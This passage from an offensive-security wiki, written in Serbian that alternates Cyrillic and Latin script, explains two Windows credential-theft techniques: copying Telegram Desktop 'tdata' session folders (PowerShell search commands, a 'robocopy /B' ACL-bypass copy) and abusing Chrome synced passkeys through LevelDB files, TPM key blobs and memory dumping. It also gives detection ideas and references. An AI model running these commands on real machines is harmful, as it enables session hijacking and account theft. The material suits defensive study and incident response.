Telegram Desktop čuva stanje autorizacije i naloga u direktorijumu **`tdata`** . Kopirana sesija može da se učita pomoću kompatibilnog alata radi autentifikacije bez lozinke naloga, dokle god je ta autorizacija važeća; ako je omogućeno šifrovanje lokalnih podataka, napadaču je potrebna i pristupna šifra. Autentifikovana sesija tada može da otkrije podatke o identitetu, metapodatke o razgovorima i članstvu, poruke i medijski sadržaj koji se može preuzeti.<sup>[[10]](#references)</sup>

### <span class="translation-source-anchor" id="discovery-and-acquisition"></span>Откривање и прибављање

Претражите и инсталиране и преносиве распореде; називи пакета Microsoft Store-а се разликују, зато набројте директоријуме пакета који садрже `TelegramMessenge` и прегледајте њихово подстабло `LocalCache\Roaming`.<sup>[[10]](#references)</sup>

```powershell
# Standard Telegram Desktop installation
$env:APPDATA + '\Telegram Desktop\tdata'

# Microsoft Store packages
Get-ChildItem "$env:LOCALAPPDATA\Packages" -Directory |
  Where-Object Name -Like '*TelegramMessenge*' |
  ForEach-Object { Get-ChildItem "$($_.FullName)\LocalCache\Roaming" -Recurse -Directory -Filter tdata -ErrorAction SilentlyContinue }

# Portable/nonstandard copies (expensive and noisy)
Get-ChildItem C:\ -Recurse -Directory -Filter tdata -ErrorAction SilentlyContinue
```

Ако обично читање не успе, а токен процеса **већ садржи и омогућава** `SeBackupPrivilege`, приступ који узима у обзир резервне копије представља резервну могућност; он не прибавља привилегију нити подиже ниво овлашћења процеса. `CreateFileW` са `FILE_FLAG_BACKUP_SEMANTICS` може да затражи семантику прављења/враћања резервних копија и заобиђе безбедносне провере датотека када су присутне потребне привилегије токена, али сама заставица не заобилази некомпатибилну браву дељења.<sup>[[10]](#references)[[11]](#references)</sup>

За датотеке које су у употреби и закључане, направите/прочитајте **копију у сенци волумена**; за датотеке блокиране ACL-ом, `robocopy /B` користи режим резервног копирања и заобилази ACL-ове датотека и директоријума.<sup>[[10]](#references)[[12]](#references)</sup>

```cmd
whoami /priv
robocopy "%APPDATA%\Telegram Desktop\tdata" "C:\Temp\tdata" /E /B
```

Имплант који штеди пропусни опсег може прво да пошаље само инвентар путања датотека, да добије идентификатор снимка и путање које C2 већ чува, а затим да отпреми само недостајуће датотеке. Зато и мали инкрементални преноси након рекурзивног пописивања `tdata` могу да представљају успешно крађено корисничко сесијско стање.<sup>[[10]](#references)</sup>

### <span class="translation-source-anchor" id="detection-and-containment"></span>Откривање и обуздавање

Повежите рекурзивни приступ директоријуму `tdata` који остварује процес који није Telegram са омогућавањем `SeBackupPrivilege`, отварањем датотека са семантиком резервног копирања, активношћу VSS-а или подређеним процесом `robocopy.exe` који користи `/B`. Такође потражите брзо пописивање директоријума `%APPDATA%` и `%LOCALAPPDATA%\Packages`, након чега следе излазне везе истог процеса. Након компромитовања, користите **Подешавања → Уређаји** (или **Приватност и безбедност → Активне сесије**) да бисте прекинули непрепознате сесије; само укључивање верификације у два корака не опозива овлашћење које је већ украдено.<sup>[[10]](#references)[[13]](#references)</sup>

## <span class="translation-source-anchor" id="passkeys--webauthn-credential-theft-from-chrome-on-windows"></span>Крађа приступних кључева / WebAuthn акредитива из Chrome-а у Windows-у

Ако се на Windows рачунару добије извршавање кода као **корисник-жртва** који користи **Chrome + синхронизоване приступне кључеве у Google Password Manager-у**, приступни кључеви постају занимљива мета након експлоатације, чак и **без администраторских права/SYSTEM-а**.<sup>[[4]](#references)</sup>

### <span class="translation-source-anchor" id="interesting-local-artifacts"></span>Занимљиви локални артефакти

```text
%LocalAppData%\Google\Chrome\User Data\<Profile>\Sync Data\LevelDB
%LocalAppData%\Google\Chrome\User Data\<Profile>\passkey_enclave_state
```

- **`Sync Data\LevelDB`** чува записе **`WebauthnCredentialSpecifics`** кодиране у protobuf формату. Процес истог корисника може да попише **RP ID**, **корисничко име**, **ID акредитива** и шифровани материјал приватног кључа за синхронизоване приступне кључеве.<sup>[[5]](#references)</sup>
- **`passkey_enclave_state`** чува стање локалног уписа уређаја, као што је **`wrapped_identity_private_key`** , и омотану тајну која се користи за опоравак синхронизованих акредитива.<sup>[[4]](#references)</sup>

Brza provera:

```powershell
Get-ChildItem "$env:LOCALAPPDATA\Google\Chrome\User Data" -Recurse -Force |
  Where-Object { $_.FullName -match 'passkey_enclave_state|Sync Data\\LevelDB' } |
  Select-Object FullName, Length, LastWriteTime
```

### <span class="translation-source-anchor" id="tpm-bound-key-blobs-can-still-be-abused-as-a-local-signing-oracle"></span>Блокови кључева везаних за TPM и даље могу да се злоупотребе као локални оракул за потписивање

Ако прегледач извезе кључ идентитета заснован на TPM-у као **`NCRYPT_OPAQUE_KEY_BLOB`** и сачува тај блок у стању доступном кориснику, малверу **није** потребно да извуче сирови приватни кључ. Може једноставно поново да увезе блок на **истој машини** и затражи од локалног TPM-а да потпише податке које контролише нападач:<sup>[[4]](#references)[[6]](#references)</sup>

```c
NCryptOpenStorageProvider(...)
NCryptImportKey(..., NCRYPT_OPAQUE_KEY_BLOB, ...)
NCryptSignHash(...)
```

То значи да **везивање за хардвер спречава извоз ван уређаја, али не и употребу од стране истог корисника на компромитованој крајњој тачки**.

### <span class="translation-source-anchor" id="practical-abuse-paths"></span>Практични начини злоупотребе

1. **Прослеђивање Pass-ta-key-а / идентитета уређаја**<sup>[[4]](#references)</sup>
   - Izlistajte `WebauthnCredentialSpecifics` iz Chrome-ovog LevelDB-a.
   - Pokrenite prijavu pomoću pristupnog ključa i pribavite novi WebAuthn izazov.
   - Upotrebite ukradeni blob `wrapped_identity_private_key` na TPM-u žrtve da biste potpisali vezu zahteva cloud autentifikatora.
   - Prosledite vrađenu potvrdu strani koja se oslanja na autentifikaciju.
   - Ovo je naročito korisno kada RP prihvata `userVerification=preferred` ili ne odbacuje potvrde sa vrednošću **`UV=0`**.
2. **Otmica UV ključa na čekanju**<sup>[[4]](#references)</sup>
   - Prisilite ponovno uključivanje u sistem brisanjem `passkey_enclave_state` ili slanjem ispravne potpisane operacije `device/forget`.
   - Ako se nakon uključivanja uređaj nađe u stanju **`uv_key_pending`**, registrujte UV javni ključ pod kontrolom napadača.
   - Ako dobavljač ne proverava atestaciju / poreklo novog UV ključa iz bezbednog hardvera, kasniji potpisi napadačevog ključa tretiraju se kao **`UV=1`**.
3. **Krađa glavne tajne / oporavak SDS-a**<sup>[[4]](#references)</sup>
   - Prisilite oporavak ili ponovno pridruživanje kako bi Chrome preuzeo sinhronizovanu glavnu tajnu pristupnih ključeva.
   - Pratite ponovno kreiranje/izmenu stavke `passkey_enclave_state`, a zatim izbacite sadržaj Chrome memorije dok se u njoj nalazi tekstualni oblik **tajne bezbednosnog domena (SDS)** .
   - Upotrebite oporavljeni SDS da dešifrujete šifrovana polja u svakom zapisu `WebauthnCredentialSpecifics` i oporavite prenosive WebAuthn privatne ključeve.

### <span class="translation-source-anchor" id="dfir--detection-ideas"></span>Ideje za digitalnu forenziku i reagovanje na incidente / otkrivanje

- Pratite **brisanje/ponovno kreiranje** stavke `passkey_enclave_state`.<sup>[[4]](#references)</sup>
- Upozorite na neuobičajen pristup stavci Chrome **`Sync Data\LevelDB`** od strane procesa koji nisu pregledači.
- Upozorite na **izbacivanje sadržaja Chrome memorije** ili sumnjiv pristup memoriji između procesa.
- Istražite ponovljene zahteve za **PIN za oporavak u Google Password Manager-u** ili neočekivano ponovno uključivanje.
- Imajte na umu da WebAuthn **`signCount`** često nije koristan za sinhronizovane pristupne ključeve jer može ostati nepromenjen, pa je klasično otkrivanje klonova nepouzdano.
## <span class="translation-source-anchor" id="references"></span>Literatura

- [1] [Unit 42 – Istraga o godinama neotkrivenih operacija usmerenih na sektore od velikog značaja](https://unit42.paloaltonetworks.com/cl-unk-1068-targets-critical-sectors/)
- [2] [0xdf – HTB/VulnLab JobTwo: fišing pomoću Word VBA makroa preko SMTP-a → dešifrovanje akreditiva za hMailServer → Veeam CVE-2023-27532 do SYSTEM nivoa](https://0xdf.gitlab.io/2026/01/27/htb-jobtwo.html)
- [3] [Check Point Research – Unutar Ink Dragon-a: otkrivanje relejne mreže i unutrašnjeg rada prikrivene ofanzivne operacije](https://research.checkpoint.com/2025/ink-dragons-relay-network-and-offensive-operation/)
- [4] [Unit 42 – Prođite s pristupnim ključem: nova površina za napad u autentifikaciji bez lozinke](https://unit42.paloaltonetworks.com/passwordless-authentication-security-risks/)
- [5] [Chromium – `webauthn_credential_specifics.proto`](https://chromium.googlesource.com/chromium/src/+/main/components/sync/protocol/webauthn_credential_specifics.proto)
- [6] [Microsoft – `NCryptCreatePersistedKey` / складиште кључева CNG](https://learn.microsoft.com/en-us/windows/win32/api/ncrypt/nf-ncrypt-ncryptcreatepersistedkey)
- [7] [0xWord – Хаковање Windows-а: напади на Microsoft системе и мреже](https://0xword.com/es/libros/99-hacking-windows-ataques-a-sistemas-y-redes-microsoft.html)
- [8] [Како складиште података Active Directory-ја заиста функционише: унутар датотеке NTDS.dit (1. део)](https://blog.chrisse.se/?p=762)
- [9] [en.hackndo.com – удаљено извлачење лозинки из Lsass-а](https://en.hackndo.com/remote-lsass-dump-passwords)
- [10] [Kaspersky Securelist – Armored Likho проширује свој арсенал за кибернетичку шпијунажу помоћу алатки Still](https://securelist.com/armored-likho-still-toolkit/121033)
- [11] [Microsoft Learn – функција CreateFileW и `FILE_FLAG_BACKUP_SEMANTICS`](https://learn.microsoft.com/en-us/windows/win32/api/fileapi/nf-fileapi-createfilew)
- [12] [Microsoft Learn – режим прављења резервних копија Robocopy-ја `/B`](https://learn.microsoft.com/en-us/windows-server/administration/windows-commands/robocopy)
- [13] [Честа питања о Telegram-у – прекидање активних сесија](https://telegram.org/faq)
- [14] [Microsoft Learn: Remote Credential Guard и Restricted Admin](https://learn.microsoft.com/en-us/windows/security/identity-protection/remote-credential-guard)
- [15] [Microsoft Learn: заштита и управљање акредитивима](https://learn.microsoft.com/en-us/windows-server/security/credentials-protection-and-management/credentials-protection-and-management)
- [16] [S12 DumpNTDS.cpp](https://github.com/S12cybersecurity/HandleRedirect/blob/main/DumpNTDS/DumpNTDS/DumpNTDS.cpp)
- [17] [VMkatz – подржани улази и брзи почетак](https://github.com/nikaiw/VMkatz)
- [18] [0xdf – HTB: Checkpoint](https://0xdf.gitlab.io/2026/10/24/htb-checkpoint.html)
- [19] [Unit 42 – QUIC и Covert: Нови RAT-ови засновани на HTTP/3 циљају владе југоисточне Азије](https://unit42.paloaltonetworks.com/custom-rats-target-southeast-asia-governments)
